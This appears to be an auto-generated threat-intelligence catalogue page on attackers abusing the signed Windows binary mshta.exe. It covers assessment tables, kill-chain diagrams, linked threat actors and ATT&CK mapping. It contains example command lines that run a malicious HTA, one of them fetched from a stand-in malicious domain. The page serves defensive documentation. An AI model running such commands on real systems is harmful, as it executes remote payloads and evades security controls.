[Catalogue](../README.md) / [Threat vectors](README.md)

# Abuse of mshta

*Threat vector · `threat::1.0` · version 1 · modified 2025-01-09 · TLP:CLEAR*

Mshta.exe is a legitimate Microsoft binary used for executing 
Microsoft HTML Application (HTA) files. Because mshta.exe is digitally signed 
by Microsoft, malicious actors often abuse it as a "Living off the Land" binary 
(LOLBin) to evade detection. Attackers can craft malicious HTA or VBScript code 
and pass it to mshta.exe, effectively bypassing many traditional endpoint 
security controls.  

Threat actors have leveraged mshta.exe to stealthily download and execute 
malicious payloads. By embedding or obfuscating their scripts within HTML 
or JavaScript code, adversaries can launch mshta.exe to pull additional 
malware from remote servers.  

Mshta.exe can also be invoked using command-line arguments that specify 
a remote or local HTA file. An example of such an abuse might look like:  

```bash
mshta.exe https://malicious[.]domain/payload.hta
```

or

```bash
mshta.exe C:\Path\To\MaliciousScript.hta
```

Once executed, mshta.exe runs with the same privileges as the invoking user 
(or higher, if misconfigurations or stolen credentials allow for elevated privileges).

| Property | Value |
| --- | --- |
| Criticality | High |
| Severity | Significant incident |
| Kill chain | Execution |
| Surface | Windows, Active Directory, Windows::Desktop, Web Servers |
| Actors | [Enterprise] APT29, UNC2452, [Enterprise] Wizard Spider, UNC1878 |
| ATT&CK | [`T1218.005`](https://attack.mitre.org/techniques/T1218/005) System Binary Proxy Execution: Mshta |
| Detection coverage | None |

> [!WARNING]
> No detection objective addresses this threat vector yet.

**On this page:** [Assessment](#assessment) · [Surface](#surface) · [Actors](#actors) · [ATT&CK techniques](#attck-techniques) · [Chaining](#chaining) · [References](#references) · [Metadata](#metadata)

## Assessment

**Criticality: High**. A High priority incident is likely to result in a demonstrable impact to public health or safety, national security, economic security, foreign relations, civil liberties, or public confidence.

**Terrain:** Adversary must have at least user-level code execution privileges on a Windows host 
where Mshta is available to run.

**Kill chain** (phase 12 of 18, stage Network Propagation): … Discovery → Privilege Escalation → **Execution** → Credential Access → Lateral Movement …

```mermaid
flowchart TB
    accTitle: Kill-chain position
    accDescr: The threat's own phase, and the phases of the threats chained to it.
    subgraph lane1["Initial Foothold"]
        direction LR
        kc1(["Reconnaissance"])
        kc2(["Weaponization"])
        kc3(["Delivery"])
        kc4(["Social Engineering"])
        kc5(["Exploitation"])
        kc6(["Persistence"])
        kc7(["Defense Evasion"])
        kc8(["Command & Control"])
    end
    subgraph lane2["Network Propagation"]
        direction LR
        kc9(["Pivoting"])
        kc10(["Discovery"])
        kc11(["Privilege Escalation"])
        kc12(["Execution<br>this threat"])
        kc13(["Credential Access"])
        kc14(["Lateral Movement"])
    end
    subgraph lane3["Action on Objectives"]
        direction LR
        kc15(["Collection"])
        kc16(["Exfiltration"])
        kc17(["Impact"])
        kc18(["Objectives"])
    end
    kc1 --> kc2
    kc2 --> kc3
    kc3 --> kc4
    kc4 --> kc5
    kc5 --> kc6
    kc6 --> kc7
    kc7 --> kc8
    kc9 --> kc10
    kc10 --> kc11
    kc11 --> kc12
    kc12 --> kc13
    kc13 --> kc14
    kc15 --> kc16
    kc16 --> kc17
    kc17 --> kc18
    lane1 --> lane2 --> lane3
    classDef phase fill:#f9fafb,stroke:#d0d5dd,color:#475467
    classDef focus stroke-width:3px
    class kc1,kc2,kc3,kc4,kc5,kc6,kc7,kc8,kc9,kc10,kc11,kc12,kc13,kc14,kc15,kc16,kc17,kc18 phase
    class kc12 focus
    classDef current fill:#eff8ff,stroke:#1570ef,color:#102a56,stroke-width:3px
    class kc12 current
    style lane1 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane2 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane3 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
```

*Shapes:* stadium = kill-chain phase; bold outline = this page. *Colours:* blue = this threat vector.

| Dimension | Assessment | Description |
| --- | --- | --- |
| Severity | Significant incident | A cyber attack which has a serious impact on a large organisation or on wider / local government, or which poses a considerable risk to central government or (inter)national essential services. |
| Impact | Data Breach<br>Reputational Damages<br>Business disruption | Non-public information has been accessed from the outside, and successfully extracted.<br>Damages to the organization public view may be achieved by using directly the access gained, or indirectly with data gathered.<br>Business disruption |
| Leverage | Spoofing<br>Elevation of privilege<br>Software installation | Threat action aimed at accessing and use of another user’s credentials, such as username and password.<br>Capacity to augment leverage over the target system by upgrading the compromised access rights<br>Software installation or code modification |
| Viability | Likely | Probable (probably) - 55-80% |
| Kill chain | Execution | Techniques that result in execution of attacker-controlled code on a local or remote system. |

## Surface

| Surface | Description |
| --- | --- |
| Windows | Microsoft Windows operating systems (all versions) |
| Active Directory | Microsoft Active Directory on-premises directory services |
| Windows::Desktop | Microsoft Windows desktop editions |
| Web Servers | HTTP servers and reverse proxies |

## Actors

| Actor | ID | Source | Description |
| --- | --- | --- | --- |
| [[Enterprise] APT29](https://attack.mitre.org/groups/G0016)<br>*also IRON RITUAL, IRON HEMLOCK, NobleBaron, Dark Halo and 10 more* | `att&ck::G0016` | att&ck | [APT29](https://attack.mitre.org/groups/G0016) is threat group that has been attributed to Russia's Foreign Intelligence Service (SVR). |
| UNC2452 | `misp::2ee5ed7a-c4d0-40be-a837-20817474a15b` | misp | Reporting regarding activity related to the SolarWinds supply chain injection has grown quickly since initial disclosure on 13 December 2020. |
| [[Enterprise] Wizard Spider](https://attack.mitre.org/groups/G0102)<br>*also UNC1878, TEMP.MixMaster, Grim Spider, FIN12 and 6 more* | `att&ck::G0102` | att&ck | [Wizard Spider](https://attack.mitre.org/groups/G0102) is a Russia-based financially motivated threat group originally known for the creation and deployment of [TrickBot](https://attack.mitre.org/software/S0266) since at least 2016. |
| UNC1878 | `misp::3c2bb7d7-a085-4594-adc7-4a20cf724abb` | misp | UNC1878 is a financially motivated threat actor that monetizes network access via the deployment of RYUK ransomware. |

## ATT&CK techniques

| Technique | Name | Tactics | Detected by | Summary |
| --- | --- | --- | --- | --- |
| [`T1218.005`](https://attack.mitre.org/techniques/T1218/005) | System Binary Proxy Execution: Mshta | Stealth | *No rule* | Adversaries may abuse mshta.exe to proxy execution of malicious .hta files and Javascript or VBScript through a trusted Windows utility. |

## Chaining

```mermaid
flowchart LR
    accTitle: Threat chaining of Abuse of mshta
    accDescr: Threat vectors linked by chaining relations, grouped by kill-chain phase.
    subgraph lane1["Execution"]
        thr1{{"Abuse of mshta"}}
        thr2{{"Abuse of Windows Utilities"}}
    end
    thr2 ==>|"implemented"| thr1
    classDef threat fill:#fdecea,stroke:#b42318,color:#3d0c09
    classDef focus stroke-width:3px
    class thr1,thr2 threat
    class thr1 focus
    style lane1 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
```

*Shapes:* hexagon = threat vector; bold outline = this page. *Lines:* thick line = composition.

### Chaining relations

| Relation | Threat vector | Family | Meaning |
| --- | --- | --- | --- |
| `implements` | [Abuse of Windows Utilities](abuse-of-windows-utilities.md) | atomicity | This TVM is implementing the bigger TVM : Abuse of Windows Utilities |

## References

| Kind | Key | Reference |
| --- | --- | --- |
| Public | 1 | [https://lolbas-project.github.io/lolbas/Binaries/Mshta/](https://lolbas-project.github.io/lolbas/Binaries/Mshta/) |
| Public | 2 | [https://evi1cg.me/archives/AppLocker_Bypass_Techniques.html#menu_index_4](https://evi1cg.me/archives/AppLocker_Bypass_Techniques.html#menu_index_4) |
| Public | 3 | [https://github.com/redcanaryco/atomic-red-team/blob/master/Windows/Payloads/mshta.sct](https://github.com/redcanaryco/atomic-red-team/blob/master/Windows/Payloads/mshta.sct) |
| Public | 4 | [https://oddvar.moe/2017/12/21/applocker-case-study-how-insecure-is-it-really-part-2/](https://oddvar.moe/2017/12/21/applocker-case-study-how-insecure-is-it-really-part-2/) |
| Public | 5 | [https://oddvar.moe/2018/01/14/putting-data-in-alternate-data-streams-and-how-to-execute-it/](https://oddvar.moe/2018/01/14/putting-data-in-alternate-data-streams-and-how-to-execute-it/) |

## Metadata

| Field | Value |
| --- | --- |
| UUID | `767f10bd-1947-44e3-b999-5fbf50d99027` |
| Schema | `threat::1.0` |
| Version | `1` |
| Created | `2025-01-09` |
| Modified | `2025-01-09` |
| TLP | clear (`TLP:CLEAR`) |
| Organisation | EC DIGIT CSOC (`56b0a0f0-b0bc-47d9-bb46-02f80ae2065a`) |

<!-- Generated by opentide (opentide generate docs). Edit the object's YAML instead: this page is rewritten on every run. -->
